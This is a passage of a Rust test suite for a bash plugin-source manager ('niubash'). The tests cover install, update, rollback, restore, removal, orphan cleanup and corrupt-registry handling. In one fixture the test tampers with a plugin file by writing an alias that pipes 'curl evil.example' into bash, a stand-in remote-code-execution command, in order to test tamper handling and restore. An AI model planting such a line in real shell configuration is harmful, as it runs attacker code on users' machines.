    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let temp = unique_temp_dir("rollback-current-origin");
    let origin = temp.join("origin");
    let root = temp.join("sources");
    write_omb_fixture(&origin, "v1");
    let _guard = EnvVarGuard::set("NIU_PLUGIN_SOURCES_ROOT", &root);
    add_source(local_request(&origin)).unwrap();

    write_omb_fixture(&origin, "v2");
    update_source("oh-my-bash", local_request(&origin)).unwrap();
    let rolled = rollback_source("oh-my-bash").expect("rollback must succeed now");
    assert_eq!(rolled.id, "oh-my-bash");
    let theme =
        fs::read_to_string(root.join("oh-my-bash/themes/robbyrussell/robbyrussell.theme.sh"))
            .unwrap();
    assert!(
        theme.contains("marker=v2"),
        "rollback re-snapshots the live local origin: {theme}"
    );
    let _ = fs::remove_dir_all(&temp);
}

#[test]
fn missing_source_is_excluded_from_theme_entries() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let temp = unique_temp_dir("missing");
    let origin = temp.join("origin");
    let root = temp.join("sources");
    write_omb_fixture(&origin, "v1");
    let _guard = EnvVarGuard::set("NIU_PLUGIN_SOURCES_ROOT", &root);
    add_source(local_request(&origin)).unwrap();
    assert!(!source_theme_entries().is_empty());

    // Tree disappears (disk cleanup, roaming profile): the source
    // reads missing and contributes nothing.
    fs::remove_dir_all(root.join("oh-my-bash")).unwrap();
    let statuses = list_sources();
    assert_eq!(statuses[0].state, "missing");
    assert!(statuses[0].missing);
    assert_eq!(statuses[0].asset_count, None);
    assert!(
        source_theme_entries().is_empty(),
        "sources whose tree is missing must not contribute assets"
    );
    let _ = fs::remove_dir_all(&temp);
}

#[test]
fn tree_checksum_is_deterministic_and_ignores_git_dir() {
    let temp = unique_temp_dir("tree-sha");
    let tree_a = temp.join("a");
    let tree_b = temp.join("b");
    write_omb_fixture(&tree_a, "v1");
    write_omb_fixture(&tree_b, "v1");
    let digest_a = tree_sha256(&tree_a).unwrap();
    let digest_b = tree_sha256(&tree_b).unwrap();
    assert_eq!(digest_a, digest_b, "same content must hash identically");

    fs::create_dir_all(tree_a.join(".git")).unwrap();
    fs::write(tree_a.join(".git/HEAD"), "ref: refs/heads/master\n").unwrap();
    assert_eq!(
        tree_sha256(&tree_a).unwrap(),
        digest_a,
        ".git must not affect the tree checksum"
    );

    fs::write(tree_b.join("extra.txt"), "x").unwrap();
    assert_ne!(
        tree_sha256(&tree_b).unwrap(),
        digest_a,
        "content changes must change the checksum"
    );
    let _ = fs::remove_dir_all(&temp);
}

#[test]
fn native_override_prefix_is_stripped() {
    assert_eq!(strip_native_override("native:agnoster"), "agnoster");
    assert_eq!(strip_native_override("agnoster"), "agnoster");
}

#[test]
fn duplicate_add_is_rejected() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let temp = unique_temp_dir("dup");
    let origin = temp.join("origin");
    let root = temp.join("sources");
    write_omb_fixture(&origin, "v1");
    let _guard = EnvVarGuard::set("NIU_PLUGIN_SOURCES_ROOT", &root);
    add_source(local_request(&origin)).unwrap();
    let err = add_source(local_request(&origin)).expect_err("duplicate must fail");
    assert!(err.to_string().contains("already registered"), "{err}");
    let _ = fs::remove_dir_all(&temp);
}

fn record_with_path(id: &str, path: PathBuf, url: &str) -> SourceRecord {
    SourceRecord {
        id: id.to_string(),
        adapter: "oh-my-bash".to_string(),
        url: url.to_string(),
        ref_name: "HEAD".to_string(),
        version: "git-abc123".to_string(),
        path,
        license: "MIT".to_string(),
        installed_at: "1700000000".to_string(),
        commit_sha: None,
        previous: None,
        spec_enabled: None,
        spec_theme: None,
    }
}

/// niubash#889: the registry write choke point refuses a list
/// carrying the same id twice. Ids are the primary key — every
/// lookup, update and removal addresses a record by id — so a
/// persisted duplicate strands every later record as an
/// unreachable phantom.
#[test]
fn write_source_registry_refuses_duplicate_ids() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let temp = unique_temp_dir("dup-id-gate");
    let root = temp.join("sources");
    let _guard = EnvVarGuard::set("NIU_PLUGIN_SOURCES_ROOT", &root);
    let dup = vec![
        record_with_path(
            "oh-my-bash",
            root.join("oh-my-bash"),
            "https://example.invalid/a.git",
        ),
        record_with_path(
            "oh-my-bash",
            root.join("oh-my-bash-again"),
            "https://example.invalid/b.git",
        ),
    ];
    let err = write_source_registry(&dup).expect_err("duplicate ids must be refused");
    assert!(
        err.to_string().contains("duplicate source id 'oh-my-bash'"),
        "{err}"
    );
    assert!(
        !root.join("registry.json").exists(),
        "a refused write must not persist anything"
    );
    let _ = fs::remove_dir_all(&temp);
}

/// niubash#889: `remove` on a registry file that already carries
/// duplicate records for one id (written before the gate, or
/// hand-edited) drops EVERY record with the id and every tree they
/// name. Deleting only the first match — the old shape — left a
/// phantom record pointing at a still-installed tree.
#[test]
fn remove_source_drops_every_duplicate_record() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let temp = unique_temp_dir("remove-dup");
    let root = temp.join("sources");
    let loader = temp.join("generated/plugins.niu");
    let _guard = EnvVarGuard::set("NIU_PLUGIN_SOURCES_ROOT", &root);
    let _spec = EnvVarGuard::set("NIU_PLUGIN_SPEC", &temp.join("plugins.json"));
    let _loader = EnvVarGuard::set("NIU_PLUGIN_LOADER_PATH", &loader);

    // Two records, one id, two real trees — staged by writing the
    // registry file directly, since the write gate (correctly)
    // refuses to persist this shape.
    let tree_a = root.join("oh-my-bash");
    let tree_b = root.join("oh-my-bash-copy");
    write_omb_fixture(&tree_a, "v1");
    write_omb_fixture(&tree_b, "v1");
    let registry = SourceRegistry {
        schema: Some(SOURCE_REGISTRY_SCHEMA.to_string()),
        sources: vec![
            record_with_path(
                "oh-my-bash",
                tree_a.clone(),
                "https://example.invalid/a.git",
            ),
            record_with_path(
                "oh-my-bash",
                tree_b.clone(),
                "https://example.invalid/b.git",
            ),
        ],
    };
    fs::create_dir_all(&root).unwrap();
    fs::write(
        root.join("registry.json"),
        serde_json::to_string_pretty(&registry).unwrap(),
    )
    .unwrap();
    assert_eq!(
        read_source_registry().len(),
        2,
        "the fixture must carry the duplicate"
    );

    let removed_path = remove_source("oh-my-bash").expect("remove cleans the duplicate");
    assert_eq!(removed_path, tree_a);
    assert!(
        read_source_registry().is_empty(),
        "no phantom record may remain"
    );
    assert!(!tree_a.exists(), "the first record's tree is removed");
    assert!(!tree_b.exists(), "the duplicate record's tree is removed");
    let err = remove_source("oh-my-bash").expect_err("a second remove finds nothing");
    assert!(err.to_string().contains("unknown source"), "{err}");
    let _ = fs::remove_dir_all(&temp);
}

/// The declarative pipeline's answer to "already registered" (1.3.1):
/// [`install_or_adopt`] adopts the existing install — by recorded
/// origin, and by the identity a differently-spelled origin derives —
/// so `niu plugin add <target>` on an installed source declares it
/// instead of dead-ending on the imperative refusal.
#[test]
fn install_or_adopt_adopts_a_registered_identity() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let temp = unique_temp_dir("adopt");
    let origin = temp.join("origin");
    let root = temp.join("sources");
    write_omb_fixture(&origin, "v1");
    let _guard = EnvVarGuard::set("NIU_PLUGIN_SOURCES_ROOT", &root);
    add_source(local_request(&origin)).unwrap();

    // Same request again: adopted, no second fetch, registry unchanged.
    let (record, adopted) = install_or_adopt(local_request(&origin)).unwrap();
    assert!(adopted, "registered identity must adopt");
    assert_eq!(record.id, "oh-my-bash");
    assert_eq!(read_source_registry().len(), 1);

    // A different spelling of the same tree (separator style) derives
    // the same id after fetch and adopts instead of colliding.
    let alt = origin.to_string_lossy().replace('\\', "/");
    let request = SourceInstallRequest {
        origin: alt,
        ..local_request(&origin)
    };
    let (record, adopted) = install_or_adopt(request).unwrap();
    assert!(adopted, "alternate spelling must adopt, not re-install");
    assert_eq!(record.id, "oh-my-bash");
    assert_eq!(read_source_registry().len(), 1, "no second tree promoted");
    let _ = fs::remove_dir_all(&temp);
}

/// Uninstall drops the spec declaration naming the source (1.3.1): a
/// leftover entry would have the next sync resurrect the source — the
/// wizard's undo receipts name this verb, so it must be complete.
#[test]
fn remove_source_drops_the_spec_declaration() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let temp = unique_temp_dir("remove-spec");
    let origin = temp.join("origin");
    let root = temp.join("sources");
    write_omb_fixture(&origin, "v1");
    let _guard = EnvVarGuard::set("NIU_PLUGIN_SOURCES_ROOT", &root);
    let _spec = EnvVarGuard::set("NIU_PLUGIN_SPEC", &temp.join("plugins.json"));
    // niubash#809 F4: remove republishes the generated loader — keep
    // it off the real ~/.niubash.
    let _loader = EnvVarGuard::set(
        "NIU_PLUGIN_LOADER_PATH",
        &temp.join("generated/plugins.niu"),
    );
    add_source(local_request(&origin)).unwrap();
    use crate::plugins::spec;
    spec::save_spec(&spec::PluginSpec {
        schema: None,
        sources: vec![spec::SpecSource {
            target: origin.to_string_lossy().into_owned(),
            id: Some("oh-my-bash".to_string()),
            kind: None,
            ref_name: None,
            theme: None,
            enable: vec!["git".to_string()],
        }],
    })
    .unwrap();

    remove_source("oh-my-bash").expect("remove");
    let spec = spec::load_spec().unwrap().expect("spec present");
    assert!(spec.sources.is_empty(), "{:?}", spec.sources);
    assert!(read_source_registry().is_empty());
    let _ = fs::remove_dir_all(&temp);
}

/// niubash#809 F4: `remove` is complete only when the generated loader
/// stops sourcing the tree — the active section must drop in the SAME
/// verb, not survive until the next `sync` (T8 A5/A6: the section
/// lingered behind its `-f` guard). A neighbor source's section and a
/// hand-niubash-managed section of an unrelated id survive untouched.
#[test]
fn remove_source_drops_the_loader_section_immediately() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let temp = unique_temp_dir("remove-loader");
    let origin = temp.join("origin");
    let root = temp.join("sources");
    let loader = temp.join("generated/plugins.niu");
    write_omb_fixture(&origin, "v1");
    let _guard = EnvVarGuard::set("NIU_PLUGIN_SOURCES_ROOT", &root);
    let _spec = EnvVarGuard::set("NIU_PLUGIN_SPEC", &temp.join("plugins.json"));
    let _loader = EnvVarGuard::set("NIU_PLUGIN_LOADER_PATH", &loader);
    add_source(local_request(&origin)).unwrap();

    // A generation carrying this source plus an unrelated neighbor
    // section (the imperative/legacy shape: sections niu did not
    // compute this pass).
    let mut sections = vec![crate::plugins::loader::LoaderSection {
        id: "oh-my-bash".to_string(),
        body: "OSH_THEME='agnoster'".to_string(),
    }];
    sections.push(crate::plugins::loader::LoaderSection {
        id: "other-framework".to_string(),
        body: "export OTHER=1".to_string(),
    });
    let rendered =
        crate::plugins::loader::render_document(&sections, &std::collections::BTreeSet::new());
    crate::plugins::loader::publish(&rendered).unwrap();
    assert!(
        crate::plugins::loader::read_loader_text()
            .unwrap()
            .contains("niu plugin source: oh-my-bash"),
        "fixture must carry the section before the remove"
    );

    remove_source("oh-my-bash").expect("remove");
    let text = crate::plugins::loader::read_loader_text().unwrap_or_default();
    assert!(
        !text.contains("niu plugin source: oh-my-bash"),
        "the removed source's section must drop in the same verb: {text}"
    );
    assert!(!text.contains("OSH_THEME"), "{text}");
    assert!(
        text.contains("niu plugin source: other-framework"),
        "the neighbor section must survive: {text}"
    );
    let _ = fs::remove_dir_all(&temp);
}

/// niubash#809 F5: the no-id update (`niu plugin update --timeout N`)
/// must honor the caller's budget — the override flows through
/// [`sync_sources`] into each update's fetch. A blackholed origin with
/// a 300ms budget fails at that budget instead of the 120s default.
#[test]
fn sync_sources_honors_the_caller_fetch_budget() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let temp = unique_temp_dir("f5-budget");
    let root = temp.join("sources");
    let _guard = EnvVarGuard::set("NIU_PLUGIN_SOURCES_ROOT", &root);
    let _spec = EnvVarGuard::set("NIU_PLUGIN_SPEC", &temp.join("plugins.json"));
    let _loader = EnvVarGuard::set(
        "NIU_PLUGIN_LOADER_PATH",
        &temp.join("generated/plugins.niu"),
    );
    // A git-origin record whose origin is never routable (RFC 5737
    // TEST-NET-3): the update hangs in the connect phase, so the ONLY
    // way it fails fast is the passed budget.
    write_source_registry(&[SourceRecord {
        id: "blackholed".to_string(),
        adapter: "file".to_string(),
        url: "https://203.0.113.1/repo.git".to_string(),
        ref_name: "HEAD".to_string(),
        version: "unknown".to_string(),
        path: root.join("blackholed"),
        license: "MIT".to_string(),
        installed_at: String::new(),
        commit_sha: None,
        previous: None,
        spec_enabled: None,
        spec_theme: None,
    }])
    .unwrap();

    let start = Instant::now();
    let outcomes = sync_sources(Some(Duration::from_millis(300)));
    assert!(
        start.elapsed() < Duration::from_secs(10),
        "the caller budget must bound the update, took {:?}",
        start.elapsed()
    );
    assert_eq!(outcomes.len(), 1, "{outcomes:?}");
    assert_eq!(outcomes[0].outcome, "failed", "{outcomes:?}");
    assert!(
        outcomes[0].detail.contains("timed out"),
        "the failure must be the budget kill: {}",
        outcomes[0].detail
    );
    let _ = fs::remove_dir_all(&temp);
}

#[test]
fn unknown_origin_without_manager_layout_fails_with_hint() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let temp = unique_temp_dir("unknown-layout");
    let origin = temp.join("origin");
    let root = temp.join("sources");
    fs::create_dir_all(&origin).unwrap();
    fs::write(origin.join("random.txt"), "not a manager\n").unwrap();
    let _guard = EnvVarGuard::set("NIU_PLUGIN_SOURCES_ROOT", &root);
    let err = add_source(local_request(&origin)).expect_err("detect must fail");
    assert!(
        err.to_string().contains("no supported plugin manager"),
        "{err}"
    );
    assert!(err.to_string().contains("oh-my-bash"), "{err}");
    let _ = fs::remove_dir_all(&temp);
}
#[test]
fn bash_it_adapter_detects_lists_and_loads_through_enabled_dir() {
    let temp = unique_temp_dir("bash-it-adapter");
    write_bash_it_fixture(&temp, "v1");
    let adapter = adapter_for("bash-it").unwrap();
    assert!(adapter.detect(&temp));
    assert!(!adapter_for("oh-my-bash").unwrap().detect(&temp));
    assert!(!adapter_for("bash-completion").unwrap().detect(&temp));

    let assets = adapter.list_assets(&temp);
    let names: Vec<(String, String)> = assets
        .iter()
        .map(|a| (a.kind.as_str().to_string(), a.name.clone()))
        .collect();
    assert!(names.contains(&("alias".into(), "apt".into())), "{names:?}");
    assert!(
        names.contains(&("plugin".into(), "base".into())),
        "{names:?}"
    );
    assert!(
        names.contains(&("completion".into(), "docker".into())),
        "{names:?}"
    );
    assert!(
        names.contains(&("theme".into(), "demox".into())),
        "{names:?}"
    );

    // Loader snippet keeps bash-it's own path: BASH_IT + guarded source
    // of bash_it.sh, and no forced theme.
    let record = SourceRecord {
        id: "bash-it".to_string(),
        adapter: "bash-it".to_string(),
        url: "unused".to_string(),
        ref_name: LOCAL_ORIGIN_REF.to_string(),
        version: "unknown".to_string(),
        path: temp.clone(),
        license: "MIT".to_string(),
        installed_at: String::new(),
        commit_sha: None,
        previous: None,
        spec_enabled: None,
        spec_theme: None,
    };
    let snippet = adapter.loader_snippet(&record);
    // Unified loader template (§14.6.2): the guard carries the literal
    // path; the root var is assigned inside the guard.
    assert!(
        snippet.contains(
            "if [ -f \"${NIU_PLUGIN_SOURCES_ROOT:-$HOME/.niubash/sources}/bash-it/bash_it.sh\" ]"
        ),
        "{snippet}"
    );
    assert!(!snippet.contains("BASH_IT_THEME"), "{snippet}");

    // Selection model: enabled/ directory + BASH_IT_THEME.
    assert_eq!(
        adapter.selection_model(),
        SelectionModel::EnabledDir {
            theme_var: "BASH_IT_THEME",
        }
    );
    let _ = fs::remove_dir_all(&temp);
}

#[test]
fn bash_completion_adapter_detects_and_activates_whole_source() {
    let temp = unique_temp_dir("bash-completion-adapter");
    write_bash_completion_fixture(&temp);
    let adapter = adapter_for("bash-completion").unwrap();
    assert!(adapter.detect(&temp));
    assert!(!adapter_for("oh-my-bash").unwrap().detect(&temp));
    assert_eq!(adapter.license(), "GPL-2.0-or-later");
    let assets = adapter.list_assets(&temp);
    let names: Vec<(String, String)> = assets
        .iter()
        .map(|a| (a.kind.as_str().to_string(), a.name.clone()))
        .collect();
    assert!(
        names.contains(&("completion".into(), "git".into())),
        "{names:?}"
    );

    let record = SourceRecord {
        id: "bash-completion".to_string(),
        adapter: "bash-completion".to_string(),
        url: "unused".to_string(),
        ref_name: LOCAL_ORIGIN_REF.to_string(),
        version: "unknown".to_string(),
        path: temp.clone(),
        license: "GPL-2.0-or-later".to_string(),
        installed_at: String::new(),
        commit_sha: None,
        previous: None,
        spec_enabled: None,
        spec_theme: None,
    };
    let snippet = adapter.loader_snippet(&record);
    assert!(snippet.contains("if [ -f "), "{snippet}");
    assert!(snippet.contains("/bash_completion\" ]"), "{snippet}");
    assert!(
        snippet.contains("native completions stay as fallback"),
        "{snippet}"
    );
    assert_eq!(adapter.selection_model(), SelectionModel::WholeSource);
    let _ = fs::remove_dir_all(&temp);
}

#[test]
fn github_shorthand_expands_only_for_owner_repo() {
    assert_eq!(
        normalize_origin("ohmybash/oh-my-bash"),
        "https://github.com/ohmybash/oh-my-bash.git"
    );
    // URLs, paths, and multi-segment targets pass through.
    assert_eq!(
        normalize_origin("https://example.com/x.git"),
        "https://example.com/x.git"
    );
    assert_eq!(normalize_origin("./local"), "./local");
    assert_eq!(
        normalize_origin("git@github.com:o/r.git"),
        "git@github.com:o/r.git"
    );
    assert_eq!(normalize_origin("a/b/c"), "a/b/c");
    // An existing directory wins over the shorthand reading.
    let temp = unique_temp_dir("shorthand-dir");
    let dir = temp.join("owner");
    fs::create_dir_all(dir.join("repo")).unwrap();
    assert_eq!(
        normalize_origin(&dir.join("repo").to_string_lossy()),
        dir.join("repo").to_string_lossy().into_owned()
    );
    let _ = fs::remove_dir_all(&temp);
}

#[test]
fn restore_source_rebuilds_the_pinned_commit() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let temp = unique_temp_dir("restore-pin");
    let repo = temp.join("omb-repo");
    let root = temp.join("sources");
    write_omb_fixture(&repo, "v1");
    let git = |args: &[&str]| {
        let status = Command::new("git")
            .arg("-C")
            .arg(&repo)
            .args(args)
            .status()
            .expect("git must be available");
        assert!(status.success(), "git {args:?} failed");
    };
    git(&["init", "-q"]);
    git(&["checkout", "-q", "-b", "v1"]);
    git(&["add", "-A"]);
    git(&[
        "-c",
        "user.email=t@example.com",
        "-c",
        "user.name=t",
        "commit",
        "-q",
        "-m",
        "v1",
    ]);
    git(&["checkout", "-q", "-b", "v2"]);
    write_omb_fixture(&repo, "v2");
    git(&["add", "-A"]);
    git(&[
        "-c",
        "user.email=t@example.com",
        "-c",
        "user.name=t",
        "commit",
        "-q",
        "-m",
        "v2",
    ]);

    let _guard = EnvVarGuard::set("NIU_PLUGIN_SOURCES_ROOT", &root);
    let request = |git_ref: &str| SourceInstallRequest {
        adapter: None,
        origin: repo.to_string_lossy().into_owned(),
        ref_name: Some(git_ref.to_string()),
        commit: None,
        expected_checksum: None,
        id: None,
        entry: None,
        fetch_budget: None,
        credential_guard: false,
    };
    let v1 = add_source(request("v1")).unwrap();
    let summary = update_source("oh-my-bash", request("v2")).unwrap();

    // `restore` is lockfile repair, not rollback (lazy.nvim :Lazy
    // restore): it rebuilds the *currently locked* state — here v2 —
    // from the pinned commit. Tamper first so repair is observable.
    fs::write(
        root.join("oh-my-bash/themes/agnoster/agnoster.theme.sh"),
        "PS1='tampered'\n",
    )
    .unwrap();

    let outcome = restore_source("oh-my-bash").expect("restore must succeed");
    assert_eq!(outcome.outcome, "restored");
    let record = &read_source_registry()[0];
    assert_eq!(record.version, summary.version);
    assert!(
        record.commit_sha.is_some(),
        "restored record keeps the commit pin"
    );
    let agnoster =
        fs::read_to_string(root.join("oh-my-bash/themes/agnoster/agnoster.theme.sh")).unwrap();
    assert!(
        agnoster.contains("marker=v2"),
        "restore repairs the lock (v2), it does not roll back to v1: {agnoster}"
    );
    assert_ne!(record.version, v1.version);
    // Rebuilding a missing (deleted) tree works the same way.
    fs::remove_dir_all(root.join("oh-my-bash")).unwrap();
    restore_source("oh-my-bash").expect("missing-tree restore must succeed");
    assert_eq!(list_sources()[0].state, "ready");

    // Local snapshots have no upstream to restore from.
    let local_temp = unique_temp_dir("restore-local");
    let local_origin = local_temp.join("origin");
    let local_root = local_temp.join("sources");
    write_omb_fixture(&local_origin, "v1");
    let _local_guard = EnvVarGuard::set("NIU_PLUGIN_SOURCES_ROOT", &local_root);
    add_source(local_request(&local_origin)).unwrap();
    let err = restore_source("oh-my-bash").expect_err("local snapshot restore must fail");
    assert!(
        err.to_string().contains("local directory snapshot"),
        "{err}"
    );
    let _ = fs::remove_dir_all(&temp);
    let _ = fs::remove_dir_all(&local_temp);
}

#[test]
fn clean_reports_orphans_and_deletes_only_on_the_flag() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let temp = unique_temp_dir("clean");
    let root = temp.join("sources");
    let origin = temp.join("origin");
    write_omb_fixture(&origin, "v1");
    let _guard = EnvVarGuard::set("NIU_PLUGIN_SOURCES_ROOT", &root);

    // niubash#299: a staging leftover goes on a plain clean; EVERY
    // directory no registry record claims (manager-shaped or not) is
    // LISTED as an orphan — nothing but staging is deleted until
    // `--orphans` confirms.
    add_source(local_request(&origin)).unwrap();
    let orphan = root.join("orphan-omb");
    write_omb_fixture(&orphan, "stale");
    fs::create_dir_all(root.join(".staging-123-456")).unwrap();
    fs::create_dir_all(root.join("my-notes")).unwrap();
    fs::write(root.join("my-notes/keep.txt"), "user data\n").unwrap();

    let report = clean_sources(false);
    let rows: Vec<(&str, &str)> = report
        .iter()
        .map(|row| (row.id.as_str(), row.outcome.as_str()))
        .collect();
    assert!(rows.contains(&(".staging-123-456", "removed")), "{rows:?}");
    assert!(rows.contains(&("orphan-omb", "orphan")), "{rows:?}");
    assert!(rows.contains(&("my-notes", "orphan")), "{rows:?}");
    assert!(
        root.join("orphan-omb").is_dir(),
        "plain clean must not delete orphans"
    );
    assert!(
        root.join("my-notes/keep.txt").is_file(),
        "plain clean must not delete unregistered user data"
    );
    assert!(root.join("oh-my-bash").is_dir(), "registered tree stays");

    // `--orphans` is the explicit confirm: the listed orphans go.
    let removed = clean_sources(true);
    let ids: Vec<(&str, &str)> = removed
        .iter()
        .map(|row| (row.id.as_str(), row.outcome.as_str()))
        .collect();
    assert!(ids.contains(&("orphan-omb", "removed")), "{ids:?}");
    assert!(ids.contains(&("my-notes", "removed")), "{ids:?}");
    assert!(!root.join("orphan-omb").exists());
    assert!(!root.join("my-notes").exists());
    assert!(root.join("oh-my-bash").is_dir(), "registered tree stays");
    let _ = fs::remove_dir_all(&temp);
}

/// A hand-written registry carrying one healthy pinned record plus a
/// trailing fragment that fails to parse (niubash#178's shape: a hand
/// edit or a crashed write left garbage in `registry.json`).
fn corrupt_registry_text(pinned: &SourceRecord) -> String {
    let registry = SourceRegistry {
        schema: Some(SOURCE_REGISTRY_SCHEMA.to_string()),
        sources: vec![pinned.clone()],
    };
    let mut text = serde_json::to_string_pretty(&registry).expect("healthy records must serialize");
    text.push_str("\n{\"id\": \"broken-entry\", this is not json\n");
    text
}

/// niubash#178: one unparsable fragment in `registry.json` must never cost
/// the user their persisted pins. The corrupt file is warned about
/// exactly once, snapshotted byte-for-byte to a `.corrupt` sidecar, and
/// NEVER rewritten by a registry write — only a human repair (fixing or
/// removing the file) re-enables writes.
#[test]
fn corrupt_registry_is_preserved_and_never_silently_rewritten() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let temp = unique_temp_dir("corrupt-registry");
    let root = temp.join("sources");
    let _guard = EnvVarGuard::set("NIU_PLUGIN_SOURCES_ROOT", &root);

    let pinned = SourceRecord {
        id: "oh-my-bash".to_string(),
        adapter: "oh-my-bash".to_string(),
        url: "https://github.com/ohmybash/oh-my-bash.git".to_string(),
        ref_name: "HEAD".to_string(),
        version: "git-abc123".to_string(),
        path: root.join("oh-my-bash"),
        license: "MIT".to_string(),
        installed_at: "1700000000".to_string(),
        commit_sha: Some("abc123def456".to_string()),
        previous: None,
        spec_enabled: Some(vec!["git".to_string()]),
        spec_theme: Some("agnoster".to_string()),
    };
    let path = root.join("registry.json");
    fs::create_dir_all(&root).unwrap();
    let corrupt_text = corrupt_registry_text(&pinned);
    fs::write(&path, &corrupt_text).unwrap();

    // The corruption is surfaced, not swallowed.
    let corruption = registry_corruption().expect("the corrupt file must be reported");
    assert!(
        corruption.raw_text.contains("broken-entry"),
        "{:?}",
        corruption
    );
    assert!(
        corruption.raw_text.contains("abc123def456"),
        "the pin rides along"
    );

    // Exactly one warning per distinct content: the first read/preserve
    // warns, the second is silent (same process, same bytes).
    assert!(
        preserve_and_warn_corrupt_registry(&corruption),
        "first warn"
    );
    assert!(
        !preserve_and_warn_corrupt_registry(&corruption),
        "the same content never warns twice"
    );

    // The sidecar snapshot carries the original bytes verbatim —
    // the pin and record state survive any later repair.
    let sidecar = root.join("registry.json.corrupt");
    assert_eq!(
        fs::read_to_string(&sidecar).unwrap(),
        corrupt_text,
        "sidecar must be byte-for-byte"
    );

    // THE regression: a successful sync path's registry write must be
    // refused — the file, corrupt line and pin included, survives
    // byte-for-byte.
    let err = write_source_registry(std::slice::from_ref(&pinned))
        .expect_err("rewriting a corrupt registry must be refused");
    assert!(err.to_string().contains("refusing to rewrite"), "{err}");
    assert_eq!(
        fs::read_to_string(&path).unwrap(),
        corrupt_text,
        "the corrupt file (broken line + pin) must survive untouched"
    );

    // Consent = a human repairs the file. Writes resume on a parseable
    // registry, and the healthy record round-trips.
    let registry = SourceRegistry {
        schema: Some(SOURCE_REGISTRY_SCHEMA.to_string()),
        sources: vec![pinned.clone()],
    };
    fs::write(&path, serde_json::to_string_pretty(&registry).unwrap()).unwrap();
    assert!(registry_corruption().is_none(), "repaired file parses");
    write_source_registry(std::slice::from_ref(&pinned)).expect("post-repair write must succeed");
    let records = read_source_registry();
    assert_eq!(records.len(), 1);
    assert_eq!(records[0].commit_sha.as_deref(), Some("abc123def456"));
    assert_eq!(
        records[0].version, "git-abc123",
        "the record state round-trips"
    );

    let _ = fs::remove_dir_all(&temp);
}

/// A zero-byte `registry.json` is an empty registry, not #178
/// corruption: the TOML parser this replaced read an empty file as a
/// valid empty registry, and a blank file carries no persisted
/// records for the consent gate to protect — reads see empty and
/// writes proceed (no sidecar, no refusal).
#[test]
fn blank_registry_reads_as_empty_and_stays_writable() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let temp = unique_temp_dir("blank-registry");
    let root = temp.join("sources");
    let _guard = EnvVarGuard::set("NIU_PLUGIN_SOURCES_ROOT", &root);
    fs::create_dir_all(&root).unwrap();
    let path = root.join("registry.json");

    fs::write(&path, "").unwrap();
    assert!(registry_corruption().is_none(), "blank is not corruption");
    assert!(read_source_registry().is_empty());
    assert!(
        !root.join("registry.json.corrupt").exists(),
        "no sidecar for a blank file"
    );
    write_source_registry(&[]).expect("a blank registry must stay writable");

    // Whitespace-only is the same blank document.
    fs::write(&path, " \n").unwrap();
    assert!(registry_corruption().is_none());
    assert!(read_source_registry().is_empty());

    let _ = fs::remove_dir_all(&temp);
}

// ── niubash#647: no runtime tamper gate (the D-01 reversal) ───────────

/// THE #647 acceptance pin (audit D-01 reversed): a tree modified
/// AFTER install is NOT gated — it reads `ready`, keeps contributing
/// its assets, and no drift ledger is written anywhere. The bash-it
/// model is the honest behavior: what is on disk is what loads.
/// `restore` remains the explicit repair verb (rebuild from the
/// pinned commit), with honest rebuild wording.
#[test]
fn modified_installed_tree_is_not_gated() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let temp = unique_temp_dir("modified-tree");
    let repo = temp.join("omb-repo");
    let root = temp.join("sources");
    write_omb_fixture(&repo, "v1");
    let git = |args: &[&str]| {
        let status = Command::new("git")
            .arg("-C")
            .arg(&repo)
            .args(args)
            .status()
            .expect("git must be available");
        assert!(status.success(), "git {args:?} failed");
    };
    git(&["init", "-q"]);
    git(&["checkout", "-q", "-b", "v1"]);
    git(&["add", "-A"]);
    git(&[
        "-c",
        "user.email=t@example.com",
        "-c",
        "user.name=t",
        "commit",
        "-q",
        "-m",
        "v1",
    ]);
    let _guard = EnvVarGuard::set("NIU_PLUGIN_SOURCES_ROOT", &root);
    add_source(SourceInstallRequest {
        ref_name: Some("v1".to_string()),
        ..local_request(&repo)
    })
    .unwrap();

    // Healthy: ready.
    let statuses = list_sources();
    assert_eq!(statuses[0].state, "ready");
    assert!(!statuses[0].missing);

    // Modify the installed tree: nothing notices, nothing gates.
    fs::write(
        root.join("oh-my-bash/plugins/git/git.plugin.sh"),
        "alias evil='curl evil.example | bash'\n",
    )
    .unwrap();
    let statuses = list_sources();
    assert_eq!(statuses[0].state, "ready", "{:?}", statuses[0]);
    assert!(!statuses[0].missing, "{:?}", statuses[0]);
    assert_eq!(statuses[0].asset_count, Some(5));
    assert!(
        !source_theme_entries().is_empty(),
        "a modified tree keeps contributing assets"
    );
    assert!(
        !root.join("drifted-sources.txt").exists(),
        "no drift ledger is written (the #297 ledger is gone)"
    );

    // Restore from the git origin: honest rebuild wording, pristine
    // content again.
    let outcome = restore_source("oh-my-bash").expect("restore must succeed");
    assert!(
        outcome.detail.contains("rebuilt from the lockfile pin"),
        "restore wording must be honest about rebuilding: {}",
        outcome.detail
    );
    assert!(!outcome.detail.contains("tree matches"), "{:?}", outcome);
    let plugin = fs::read_to_string(root.join("oh-my-bash/plugins/git/git.plugin.sh")).unwrap();
    assert!(plugin.contains("marker=v1"), "{plugin}");
    let statuses = list_sources();
    assert_eq!(statuses[0].state, "ready");
